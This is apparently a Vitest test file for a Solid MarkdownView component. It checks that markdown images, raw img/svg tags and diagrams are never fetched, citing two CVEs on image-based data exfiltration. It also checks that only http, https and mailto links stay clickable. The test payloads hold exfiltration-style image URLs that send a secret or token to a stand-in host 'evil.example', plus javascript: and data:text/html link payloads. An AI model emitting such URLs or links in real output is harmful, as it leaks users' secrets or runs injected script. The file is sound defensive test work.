import { render } from "@solidjs/testing-library";
import { describe, expect, it, vi } from "vitest";

import { MarkdownView } from "../src/solid/index.js";
import { settle } from "./helpers.js";

describe("MarkdownView external-image and diagram auto-fetch guard (CVE-2025-32711 / CVE-2025-54132)", () => {
  it("never renders img, svg, iframe, object, or auto-fetched links for inline or reference markdown images", async () => {
    const fetchSpy = vi.spyOn(globalThis, "fetch").mockRejectedValue(new Error("unexpected fetch"));
    try {
      const payload = [
        "Inline image: ![secret leak](https://evil.example/?secret=123)",
        "",
        "Reference image: ![ref alt][exfil]",
        "",
        "[exfil]: https://evil.example/ref?token=abc",
        "",
        'Raw HTML tag: <img src="https://evil.example/raw.png" alt="raw" />',
        "",
        'Raw SVG tag: <svg><image href="https://evil.example/x.svg" /></svg>',
        "",
        "```mermaid",
        "graph LR",
        "  A --> B",
        "```",
      ].join("\n");

      const view = render(() => <MarkdownView text={payload} />);
      await settle();

      expect(view.container.querySelectorAll("img")).toHaveLength(0);
      expect(view.container.querySelectorAll("svg")).toHaveLength(0);
      expect(view.container.querySelectorAll("iframe, object, embed")).toHaveLength(0);
      expect(view.container.querySelectorAll("a")).toHaveLength(0);
      expect(view.container.textContent).toContain("![secret leak](https://evil.example/?secret=123)");
      expect(view.container.textContent).toContain("![ref alt][exfil]");
      expect(view.container.textContent).toContain("graph LR");
      expect(fetchSpy).not.toHaveBeenCalled();
    } finally {
      fetchSpy.mockRestore();
    }
  });

  it("keeps safe clickable http/https/mailto links while blocking unsafe link schemes", async () => {
    const payload = [
      "Read [Safe Docs](https://docs.example.com/guide?tab=web) or email [Support](mailto:foo@example.com).",
      "",
      "Unsafe [Click](javascript:alert) and [Data](data:text/html,%3Cscript%3E).",
    ].join("\n");

    const view = render(() => <MarkdownView text={payload} />);
    await settle();

    const links = Array.from(view.container.querySelectorAll("a"));
    expect(links).toHaveLength(2);
    expect(links[0]?.getAttribute("href")).toBe("https://docs.example.com/guide?tab=web");
    expect(links[0]?.getAttribute("target")).toBe("_blank");
    expect(links[0]?.getAttribute("rel")).toBe("noopener noreferrer");
    expect(links[0]?.textContent).toBe("Safe Docs");
    expect(links[1]?.getAttribute("href")).toBe("mailto:foo@example.com");
    expect(view.container.querySelectorAll("script")).toHaveLength(0);
    expect(view.container.textContent).toContain("Unsafe Click and Data.");
  });
});
